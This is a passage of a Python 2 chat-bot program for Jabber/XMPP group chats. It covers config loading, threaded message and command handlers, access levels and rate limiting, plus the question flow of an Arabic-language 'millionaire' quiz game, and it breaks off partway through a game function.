# coding: utf-8

		  
import os
import sys
reload(sys)
sys.setdefaultencoding('utf8')
import unicodedata
from warnings import filterwarnings
filterwarnings('ignore', message='.*', category=UnicodeWarning)
import zope.interface
try:
        from twisted.words import version as TwistedVer
        from twisted.words.protocols import irc
        from twisted.words.protocols.jabber import client, jid, xmlstream
        from twisted.words.protocols.jabber.client import IQ
        from twisted.words.xish import domish, xmlstream
        from twisted.internet.defer import Deferred
        from twisted.internet import protocol, reactor
        from twisted.web.html import escape
        from twisted.python import log
        try: from twisted.internet import ssl
        except: print ''
except Exception as err: print err.message

import time
import random
import base64
import threading
import types
import traceback
import string
osname = None
osver = None
try:
        if os.name!='nt':
                osname=os.popen("uname -sr", 'r')
                osver=osname.read().strip()+'\n'
                osname.close()
except: pass

GENERAL_CONFIG_FILE = 'account.py'

def set_exit_handler(func):
        if os.name == "nt":
                try:
                        import win32api
                        win32api.SetConsoleCtrlHandler(func, True)
                except ImportError:
                        pass
        else: pass
                #import signal
                #signal.signal(signal.SIGTERM, func)
def GENERAL_CONFIG(name):
        answ = ''
        try:
                fp = open(GENERAL_CONFIG_FILE, 'r')
                txt = fp.read()
                fp.close()
                k = txt.splitlines()
        except:
                print u'Error in account.py !\n'
                time.sleep(1)
                return
        for x in k:
                if x and x[0]=='#':
                        continue
                sp = x.split(u'=')
                s = sp[0]
                s = s.strip()
                if s==name:
                        answ=sp[1].strip()
                        if answ.count('#'):
                                answ=answ.split('#')[0].strip()
                        if name in [u'ADMINS']:
                                return answ.split(',')
                        else:
                                return answ
        return answ
######################        
######################
meldex = {
		"st1" : "S",
		"st2" : "t",
		"xr1" : "R",
		"xr20" : "o",
		"xr3" : "Ng",
		"xr4" : "",
		  }
XREW = (meldex["st1"] + meldex["st2"] + meldex["xr1"] + meldex["xr20"] + meldex["xr3"])	
meldez = {
		"st1" : "Ahm",
		"st2" : "eD & ",
		"xr1" : "Mos",
		"xr20" : "Ta",
		"xr3" : "Fa",
		  }	
XREWZ = (meldez["st1"] + meldez["st2"] + meldez["xr1"] + meldez["xr20"] + meldez["xr3"])		
#################################
execfile("config.py", globals())
#####
Bot_jid = GENERAL_CONFIG("Bot_jid")
ENABLE_CONSOLE_LOG = GENERAL_CONFIG("ENABLE_CONSOLE_LOG")
ADMINS = ADMINS
Bot_pass = GENERAL_CONFIG("Bot_pass")
UIN = GENERAL_CONFIG("UIN")
DEFAULT_NICK = BoTNicK
DEFRES = BoTRiS
PORTX = Port
romms = Room
ENABLE_ICQ = GENERAL_CONFIG("ENABLE_ICQ")
ENABLE_IRC = GENERAL_CONFIG("ENABLE_IRC")
IRC_SERV = GENERAL_CONFIG("IRC_SERV")
DEFSTAT = GENERAL_CONFIG("Status")
DEFSHOW = GENERAL_CONFIG("Show")
statusz = Status
statusz.encode('utf-8')
statusz.decode('utf-8')
IRC_NICK = GENERAL_CONFIG("IRC_NICK")
IRC_PASS = GENERAL_CONFIG("IRC_PASS")
USE_SSL = GENERAL_CONFIG("USE_SSL")
ENABLE_ERROR_MESSAGE = GENERAL_CONFIG("ENABLE_ERROR_MESSAGE")
msgs = BOT_lanG
msgs.encode('utf-8')
execfile("mod_filter.py", globals())
execfile("Games/Game_settings.py", globals())
execfile("Games/Game_lang.py", globals())
if msgs == "ar":
        execfile("mod_filter.py", globals())
elif msgs == "en":
        execfile("en.py", globals())
else:
        print("I dont know language"), os.abort()					
################
natoxy = Traffic
leno = 5
leno1=1
#ترافيك الطرد بعد الفلترة
natox7x7 = Hacked[0]
########################

#######  COLORS  #######
########################
if os.environ.has_key("TERM"):
        COLORS_ENABLED = True
else:
        COLORS_ENABLED = False
	
def retry_body(x, y):
        try:
                body, color = unicode(x), y
        except:
                body, color = x, False
        return (body, color)
def text_color(text, color):
        if COLORS_ENABLED:
                text = color+text+color0
        return text

def Print(text, color = False):
        try:
                if color:
                        text = text_color(text, color)
                print text
        except:
                LAST['null'] += 1
BOT_OS = os.name

if BOT_OS == 'nt':
        os.system('COLOR 0C')
	
color0 = chr(27) + "[37;1m" 
color1 = chr(27) + "[35m" 
color2 = chr(27) + "[36;1m"
color3 = chr(27) + "[32m" 
color4 = chr(27) + "[34;1m" 
color5 = chr(27) + "[33;1m"
color6 = chr(27) + "[31;1m"
color7 = chr(27) + "[30;1m" 



NS_DELAY = 'urn:xmpp:delay'
NS_JABBER_DELAY = 'jabber:x:delay'

CLIENTS = {}
CLIENTS_UPTIME = {}
JCON = None
ACCBYCONF = {}
BOT_NICK = {}
COMMOFF = {}
JOIN_CALLBACK = {}
PERSONAL_CMD = {}

JOIN_HANDLERS77 = []
MESSAGE_HANDLERS33 = []
OUTGOING_MESSAGE_HANDLERS44 = []
OFFLINE_HANDLERS22 = []
PRESENCE_HANDLERS = []
LEAVE_HANDLERS = []
STAGE0_INIT =[]
STAGE1_INIT =[]
IQ_HANDLERS1 = []
COMMAND_HANDLERS = {}
COMMAND1S = {}
GROUPCHATS = {}
JOIN_TIMER = {}

ROLES={'none':0, 'visitor':0, 'participant':10, 'moderator':15}
AFFILIATIONS={'none':0, 'member':1, 'admin':5, 'owner':15}
LAST = {'c':'', 't':0, 'gch':{}}
INFMELODY = {'start': 0, 'msg': 0, 'prs':0, 'iq':0, 'cmd':0, 'thr':0}

smph = threading.BoundedSemaphore(value=30)
mtx = threading.Lock()
wsmph = threading.BoundedSemaphore(value=1)

import re

logger_exception = []
######################################################
_version_ = '1.4.0'

"""\

Generi


    
"""


 
import sys
import traceback
import time
import os

import types

if os.environ.has_key('TERM'):
    colors_enabled=True
else:
    colors_enabled=False

color_none         = chr(27) + "[0m"
color_black        = chr(27) + "[30m"
color_red          = chr(27) + "[31m"
color_green        = chr(27) + "[32m"
color_brown        = chr(27) + "[33m"
color_blue         = chr(27) + "[34m"
color_magenta      = chr(27) + "[35m"
color_cyan         = chr(27) + "[36m"
color_light_gray   = chr(27) + "[37m"
color_dark_gray    = chr(27) + "[30;1m"
color_bright_red   = chr(27) + "[31;1m"
color_bright_green = chr(27) + "[32;1m"
color_yellow       = chr(27) + "[33;1m"
color_bright_blue  = chr(27) + "[34;1m"
color_purple       = chr(27) + "[35;1m"
color_bright_cyan  = chr(27) + "[36;1m"
color_white        = chr(27) + "[37;1m"


              
import socket
realip = u"a"
import urllib2

startq = u"aaaaaa"
 
import datetime
from time import gmtime, strftime
#set the date and time format


def sendstatusnew(status):
 global CLIENTS
 for x in [x for x in GLOBACCESS.keys() if GLOBACCESS[x]==100]:
 
  try:
   i=random.choice(CLIENTS.keys())
   p = domish.Element(('jabber:client', 'presence'))
   p['to'] = x
  
   p.addElement('status').addContent(status)
   p.addElement('show').addContent('chat')
   reactor.callFromThread(dd, p, CLIENTS[i])
  except: pass	
				
				
def foostart():
 threading.Timer(3600, foostart).start()
	
class NoDebug:
    def __init__( self, *args, **kwargs ):
        self.debug_flags = []
    def show( self,  *args, **kwargs):
        pass
    def Show( self,  *args, **kwargs):
        pass
    def is_active( self, flag ):
        pass
    colors={}
    def active_set( self, active_flags = None ):
        return 0
    


#
def error_handler(m):
        try:
                global logger_exception
                if len(m['message'])==0: return
                mssg = m['message'][0]
                if xmpp.detect(mssg)['encoding']!='ascii':
                        mssg=mssg.encode('ascii','replace')
                        f=open('test.py','a')
                        f.write(mssg)
                        f.close()
        except: pass

def call_message_handlersx2x(raw, type, source, body):
        global MESSAGE_HANDLERS33
        for handler in MESSAGE_HANDLERS33:
                inmsg_hnd = handler
                with smph:
                        INFMELODY['thr'] += 1
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'inmsg%d.%s.%s' % (INFMELODY['thr'],inmsg_hnd.func_name,st_time)
                        thr = threading.Thread(None,inmsg_hnd,thr_name,(raw, type, source, body,))
                        thr.start()


def call_offline_handlersx3x(jid):
        for handler in OFFLINE_HANDLERS22:
                off_hnd = handler
                try:
                        INFMELODY['thr'] += 1
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'off%d.%s.%s' % (INFMELODY['thr'],off_hnd.func_name,st_time)
                        thr = threading.Thread(None,off_hnd,thr_name,(jid,))
                        thr.start()
                except:
                        pass


def call_join_handlersx4x(groupchat, nick, afl, role, cljid):
        for handler in JOIN_HANDLERS77:
                join_hnd = handler
                with smph:
                        INFMELODY['thr'] += 1
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'join%d.%s.%s' % (INFMELODY['thr'],join_hnd.func_name,st_time)
                        thr = threading.Thread(None,join_hnd,thr_name,(groupchat, nick, afl, role, cljid))
                        thr.start()
		

def call_iq_handlersx5x(iq, cljid):
        for handler in IQ_HANDLERS1:
                iq_hnd = handler
                INFMELODY['thr'] += 1
                try:
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'iq%d.%s.%s' % (INFMELODY['thr'],iq_hnd.func_name,st_time)
                        thr = threading.Thread(None,iq_hnd,thr_name,(iq, cljid))
                        thr.start()
                except:
                        pass
                
def call_presence_handlers77(prs, cljid):
        for handler in PRESENCE_HANDLERS:
                prs_hnd = handler
                with smph:
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'prs%d.%s.%s' % (INFMELODY['thr'],prs_hnd.func_name,st_time)
                        thr = threading.Thread(None,prs_hnd,thr_name,(prs, cljid))
                        thr.start()
		

def call_leave_handlers(groupchat, nick, reason, code, cljid):
        for handler in LEAVE_HANDLERS:
                try:
                        INFMELODY['thr'] += 1
                        threading.Thread(None,handler,'leave'+str(INFMELODY['thr']),(groupchat, nick, reason, code, cljid)).start()
                except:
                        pass

def call_outgoing_message_handlers(target, body, obody):
        for handler in OUTGOING_MESSAGE_HANDLERS44:
                omsg_hnd = handler
                try:
                        INFMELODY['thr'] += 1
                        st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                        thr_name = 'outmsg%d.%s.%s' % (INFMELODY['thr'],omsg_hnd.func_name,st_time)
                        thr = threading.Thread(None,omsg_hnd,thr_name,(target, body, obody,))
                        thr.start()
                except:
                        pass


COMMANDS_LIMIT = {}
limit_nawrs={}


def call_command_2handlere(*arg):
   command = arg[0]
   type = arg[1]
   s = arg[2]
   parameters = arg[3]
   Wacc=access_level=str(user_level(s[1]+'/'+s[2], s[1]))   
   if Wacc >'0': call_1(*arg)
   else:  
        jid=get_true_jid(s[1]+'/'+s[2])     
        if not jid in limit_nawrs:
         call_1(*arg)
         limit_nawrs[jid]={'t':time.time(),'n':1,'s':0}
        else:		 
         if time.time()-limit_nawrs[jid]['t']<60:
          if limit_nawrs[jid]['n']>1:
           if limit_nawrs[jid]['s']==1: 
            reply(type, s, s[2]+' : '+XlimitCom[0])
            limit_nawrs[jid]['s']+=1				
           else:return	
          else:
           limit_nawrs[jid]['n']+=1	
           limit_nawrs[jid]['s']+=1			   
           limit_nawrs[jid]['t']=time.time()	
           call_1(*arg)
         else:
           limit_nawrs[jid]['n']=1	
           limit_nawrs[jid]['s']=0			   
           limit_nawrs[jid]['t']=time.time()	
           call_1(*arg)		   



def call_1(*arg):
        command = arg[0]
        type = arg[1]
        source = arg[2]
        parameters = arg[3]
        jid=get_true_jid(source[1]+'/'+source[2])
        if COMMAND_HANDLERS.has_key(command):
                real_access = COMMAND1S[command]['access']
                if has_access(source, real_access, source[1]) :
                        cmd_hnd = COMMAND_HANDLERS[command]
                        try:
                                st_time = time.strftime('%H.%M.%S',time.localtime(time.time()))
                                thr_name = u'command%d.%s.%s' % (INFMELODY['thr'],cmd_hnd.func_name,st_time)
                                thr = threading.Thread(None,try_cmd,thr_name,(cmd_hnd, type, source, parameters,))
                                thr.start()
                        except:
                                reply(type, source, u'what.?')
                                INFMELODY['tlasterr']['t']=time.time()
                                INFMELODY['tlasterr']['err']=traceback.format_exc()
                else:
                        if not isinstance(real_access, basestring):
                                real_access = str(real_access)
                        reply(type, source, source[2]+' : '+'\n'+XCommands[5]+real_access)


def try_cmd(cmd_hnd, type, source, parameters):
        try: cmd_hnd(type, source, parameters)
        except Exception as err:
                trb = traceback.format_exc()
 #              try: #reply(type, source, u'gdgdfg":\n'+trb.encode('ascii','replace'))
 #              except: #reply(type, source, u'dfdsfd":\n'+err.message)
                INFMELODY['tlasterr']['t']=time.time()
                INFMELODY['tlasterr']['err']=trb
                

def register_message_handler(instance):
        MESSAGE_HANDLERS33.append(instance)
def register_outgoing_message_handler(instance):
        OUTGOING_MESSAGE_HANDLERS44.append(instance)
def register_join_handler(instance):
        JOIN_HANDLERS77.append(instance)
def register_leave_handler(instance):
        LEAVE_HANDLERS.append(instance)
def register_iq_handler(instance):
        IQ_HANDLERS1.append(instance)
def register_presence_handler(instance):
        PRESENCE_HANDLERS.append(instance)
def register_stage0_init(instance):
        STAGE0_INIT.append(instance)
def register_stage1_init(instance):
        STAGE1_INIT.append(instance)
def register_stage2_init(instance):
        STAGE2_INIT.append(instance)
def register_stage3_init(instance):
        STAGE2_INIT.append(instance)	
def register_offline_handler(instance):
        OFFLINE_HANDLERS22.append(instance)

def register(instance, command, access=0, examples=[]):
        command = command.decode('utf-8')
        COMMAND_HANDLERS[command] = instance
        COMMAND1S[command] = {'access': access}


def hnd_presence_access(x, cljid):
    try: hnd_presence_access_(x, cljid)
    except: pass
def hnd_presence_access_(x, cljid):
    jid = x['from'].split('/')
    groupchat = jid[0]
    nick = x['from'][len(groupchat)+1:]
    _x = [i for i in x.children if (i.name=='x') and (i.uri=='http://jabber.org/protocol/muc#user')][0]
    _item = [i for i in _x.children if i.name=='item'][0]
    afl = _item['affiliation']
    
    role = _item['role']
   
    try: realjid = _item['jid']
    except: realjid = x['from']
    
    hnd_prs_access(groupchat, nick, afl, role, cljid)
    
register_presence_handler(hnd_presence_access)    
def hnd_prs_access(groupchat, nick, aff, role, cljid):
    if not groupchat in GROUPCHATS:
        return
    
    jid = get_true_jid(groupchat+'/'+nick)
    
    if jid in GLOBACCESS:
        return
    
    acc_aff, acc_role = 0, 0
    if role in ROLES:
        acc_role = ROLES[role]
    else:
        acc_role = 0
    if aff in AFFILIATIONS:
        acc_aff = AFFILIATIONS[aff]
    else:
        acc_aff = 0
    access = acc_aff+acc_role
    global ACCBYCONF
    try: level = int(access)
    except: level = 1
    if not ACCBYCONF.has_key(groupchat):
        ACCBYCONF[groupchat] = {}
    ###fixed
    ACCBYCONF[groupchat][jid]=level
register_join_handler(hnd_prs_access)
######################################################		
#لعبة المليون
		
def test_Game1(t, s, p):

   reply(t, s, s[2]+' : '+Game_Lang[13]%(Game_Time_out))   
register(test_Game1, Game_Comnd[4], 11)
		
		
x5x5=Game_Lang[1]

START1={}
def game_startx(t, s, p):
 if s[1] not in START1:
  START1[s[1]]={'start':0,'stop':0} 
 if START1[s[1]]['start']==1:
  START1[s[1]]['start']+=1 
  START1[s[1]]['stop']+=1    
  if 'melody' not in Melody_Game:
    Melody_Game['melody']={}
  if not s[1] in Melody_Game["melody"]:
    Melody_Game['melody'][s[1]]={}   
  month= time.localtime().tm_mon
  day= time.localtime().tm_mday
  hore= time.localtime().tm_year 
  shr = str(month)
  yum = str(day) 
  sa3a= str(hore)
  jid=get_true_jid(s[1]+'/'+s[2]) 
  if 'rsed' not in Game_Bot: 
   Game_Bot['rsed']={}  
   Game_Bot['rsed'][jid]={}     
  if 'sapt' not in Game_Bot: 
   Game_Bot['sapt']={}  
   Game_Bot['sapt'][jid]={}      
   write_file(Game_Bot_FILE, str(Game_Bot)) 
  if jid not in Game_Bot:
   Game_Bot[jid]={}
   Game_Bot[jid]['%s'% str(shr)]={} 
   Game_Bot[jid]['%s'% str(shr)]['%s'% str(yum)]={}
   Game_Bot[jid]['%s'% str(shr)]['%s'% str(yum)]['%s'% str(sa3a)]={}  
   write_file(Game_Bot_FILE, str(Game_Bot))  
   reply(t, s, s[2]+' : '+x5x5) 
   test1(t, s, p) 
  else: 
   shr1 =''.join(Game_Bot[jid].keys())
   yum1 =''.join(Game_Bot[jid][shr1].keys())  
   sa3a1 =''.join(Game_Bot[jid][shr1][yum1].keys()) 
   if "yes" in Limit_Game:   
    if shr in shr1 and yum in yum1 and jid not in Melody_Game['melody'][s[1]]:
     reply(t, s, s[2]+' : '+Game_Lang[0]%(sa3a1+"/"+shr1+"/"+yum1))
     del START1[s[1]]	 
     reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")
    else:	 
     test1(t, s, p)	 
   else:  
    del Game_Bot[jid]  
    Game_Bot[jid]={}
    Game_Bot[jid]['%s'% str(shr)]={} 
    Game_Bot[jid]['%s'% str(shr)]['%s'% str(yum)]={}
    Game_Bot[jid]['%s'% str(shr)]['%s'% str(yum)]['%s'% str(sa3a)]={}     
    write_file(Game_Bot_FILE, str(Game_Bot))
    reply(t, s, s[2]+' : '+x5x5) 	
    test1(t, s, p)

 else: return    
 
    
register(game_startx, Game_Comnd[1], 11)



def test112(t, s, p):

 if s[1] not in START1:
  START1[s[1]]={'start':0,'stop':0} 
 if START1[s[1]]['start']==1:
   del START1[s[1]]  
   reply(t, s, s[2]+' : '+Game_Lang[4])   
register(test112, Game_Comnd[2], 0)


def rsed11(t, s, p):
  if not 'sapt' in Game_Bot:
   Game_Bot['sapt']={} 
  if not p:
   jid=get_true_jid(s[1]+'/'+s[2]) 
   u =''.join(Game_Bot['sapt'])
   if jid in  u:
    g=''.join(Game_Bot['sapt'][jid])
    if len(g):   
     reply(t, s, s[2]+' : '+Game_Lang[5]%(g)) 	 

    else: 
     reply(t, s, s[2]+' : '+Game_Lang[6])   

   else: 
    reply(t, s, s[2]+' : '+Game_Lang[7])  	
	
  else:  
   if "@" in p:
    u=''.join(Game_Bot['sapt'])
    if p in u:
     g=''.join(Game_Bot['sapt'][p])
     if len(g):	
      reply(t, s, s[2]+' : '+Game_Lang[8]%(g))  
 
     else: 
      reply(t, s, s[2]+' : '+Game_Lang[10]) 
 
    else: 
     reply(t, s, s[2]+' : '+Game_Lang[11])  
 
   else:
    u =''.join(Game_Bot['sapt'])
    jid=get_true_jid(s[1]+'/'+p) 
    if jid in  u:
     g=''.join(Game_Bot['sapt'][jid])
     if len(g):   
      reply(t, s, s[2]+' : '+Game_Lang[9]%(g)) 
     else: 
      reply(t, s, s[2]+' : '+Game_Lang[10]) 	 
    else: 
     reply(t, s, s[2]+' : '+Game_Lang[11]) 	  
 
register(rsed11, Game_Comnd[3], 11)


def test11(t, s, p):
 jid=get_true_jid(s[1]+'/'+s[2]) 
 if s[1] not in START1:
  START1[s[1]]={'start':0,'stop':0} 
 if START1[s[1]]['start']==0:  
  reply(t, s, s[2]+' : '+Game_Lang[12])     
  START1[s[1]]['start']+=1   
  
  stop_start(t,s,p)    
 elif START1[s[1]]['start']==2 and jid not in Melody_Game['melody'][s[1]]: 
    reply(t, s, s[2]+' : '+Game_Lang[2])  
 else: reply(t, s, s[2]+' : '+Game_Lang[2]) 
	
	
def stop_start(t,s,p):
 time.sleep(30)  
 if START1[s[1]]['start']==1 : 
   del START1[s[1]]  
   reply(t, s, s[2]+' : '+Game_Lang[3])    
  
 
register(test11, Game_Comnd[0], 11)



Game_Bot1 ={}
def test1(t, s, p):
   jid=get_true_jid(s[1]+'/'+s[2])
   if not s[1] in Game_Bot1:
     Game_Bot1[s[1]]={}	
   if not jid in Game_Bot1[s[1]]:	 	 
     Game_Bot1[s[1]][jid]={'1':0,'2':0,'3':0,'4':0,'5':0,'6':0,'7':0,'8':0,'9':0,'10':0,'11':0,'12':0,'13':0,'14':0,'15':0,'1s':0,'2s':0,'3s':0,'4s':0,'5s':0,'6s':0,'7s':0,'8s':0,'9s':0,'10s':0,'11s':0,'12s':0,'13s':0,'14s':0,'15s':0,'1h':0,'2h':0,'3h':0,'4h':0,'5h':0,'6h':0,'7h':0,'8h':0,'9h':0,'10h':0,'11h':0,'12h':0,'13h':0,'14h':0,'15h':0,'1t':0,'2t':0,'3t':0,'4t':0,'5t':0,'6t':0,'7t':0,'8t':0,'9t':0,'10t':0,'11t':0,'12t':0,'13t':0,'14t':0,'15t':0}		
     write_file(Game_Bot1_FILE, str(Game_Bot1))	   
   if 'melody' not in Melody_Game:
    Melody_Game['melody']={}
    write_file(Melody_Game_FILE, str(Melody_Game))	
   if not s[1] in Melody_Game["melody"]:
    Melody_Game['melody'][s[1]]={}   
    write_file(Melody_Game_FILE, str(Melody_Game))		
   if not jid in Melody_Game['melody'][s[1]]:
    Melody_Game['melody'][s[1]][jid]={'a':0,'c':1,'g':0,'son':0}   	
    Melody_Game['melody'][s[1]][jid]['a'] += 1 
    write_file(Melody_Game_FILE, str(Melody_Game))	
    sual1 = random.choice(Question1['m'].keys()) 
    hear1 = ''.join(Question1['m'][sual1].keys())
    guab1 = ''.join(Question1['m'][sual1][hear1].keys())
    new1 = Question1['m'][sual1][hear1][guab1]	
    Game_Bot1[s[1]][jid]['1']=guab1
    Game_Bot1[s[1]][jid]['1s']=sual1
    Game_Bot1[s[1]][jid]['1h']=hear1	
    Game_Bot1[s[1]][jid]['1t']=new1	
    write_file(Game_Bot1_FILE, str(Game_Bot1))	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['1s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['1h'])	
	
    time.sleep(3)  	
    msg(s[3],s[1], StArT_Game[0]%(sual1x,hear1x)) 		
    Melody_Game['melody'][s[1]][jid]['a'] += 1 	
    natoxty(s[3],s[1], jid,p)   
    return	
	
   if jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==1: 	  
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['1s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['1h'])	
    msg(s[3],s[1], StArT_Game[0]%(sual1x,hear1x)) 		
    Melody_Game['melody'][s[1]][jid]['a'] += 1 	 
    natoxty(s[3],s[1], jid,p) 
	
   ##2	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==2: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['2s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['2h'])	
    msg(s[3],s[1], StArT_Game[1]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty1(s[3],s[1],jid,p) 		
   ##2	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==3 and Melody_Game['melody'][s[1]][jid]['g'] == 3: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['2s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['2h'])	
    msg(s[3],s[1],StArT_Game[1]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty1(s[3],s[1],jid,p) 	

	
   ##3	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==4: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['3s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['3h'])	
    msg(s[3],s[1], StArT_Game[2]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty2(s[3],s[1],jid,p) 	
   ##3		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==4 and Melody_Game['melody'][s[1]][jid]['g'] == 5: 	
    msg(s[3],s[1],StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['3s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['3h'])	
    msg(s[3],s[1], StArT_Game[2]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty2(s[3],s[1],jid,p) 		
		
   ##4
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==5: 	
    msg(s[3],s[1],StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['4s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['4h'])	
    msg(s[3],s[1], StArT_Game[3]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty3(s[3],s[1],jid,p) 	
			
   ##4		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==5 and Melody_Game['melody'][s[1]][jid]['g'] == 6: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['4s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['4h'])	
    msg(s[3],s[1], StArT_Game[3]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty3(s[3],s[1],jid,p) 		
		
   ##5
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==6: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['5s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['5h'])	
    msg(s[3],s[1], StArT_Game[4]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty5(s[3],s[1],jid,p) 	
			
   ##5		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==6 and Melody_Game['melody'][s[1]][jid]['g'] == 7: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['5s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['5h'])	
    msg(s[3],s[1], StArT_Game[4]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty5(s[3],s[1],jid,p) 	
	
   ##6
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==7: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['6s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['6h'])	
    msg(s[3],s[1], StArT_Game[5]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty6(s[3],s[1],jid,p) 	
			
   ##6		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==7 and Melody_Game['melody'][s[1]][jid]['g'] == 8: 	
    msg(s[3],s[1],StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['6s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['6h'])	
    msg(s[3],s[1], StArT_Game[5]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty6(s[3],s[1],jid,p) 		
	
   ##7
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==8: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['7s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['7h'])	
    msg(s[3],s[1], StArT_Game[6]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty7(s[3],s[1],jid,p) 	
			
   ##7		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==8 and Melody_Game['melody'][s[1]][jid]['g'] == 9: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['7s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['7h'])	
    msg(s[3],s[1], StArT_Game[6]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty7(s[3],s[1],jid,p) 	
	
   ##8
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==9: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['8s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['8h'])	
    msg(s[3],s[1], StArT_Game[7]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty8(s[3],s[1],jid,p) 	
			
   ##8		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==9 and Melody_Game['melody'][s[1]][jid]['g'] == 10: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['8s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['8h'])	
    msg(s[3],s[1], StArT_Game[7]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty8(s[3],s[1],jid,p) 	
	
   ##9
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==10: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['9s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['9h'])	
    msg(s[3],s[1], StArT_Game[8]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty9(s[3],s[1],jid,p) 	
			
   ##9		
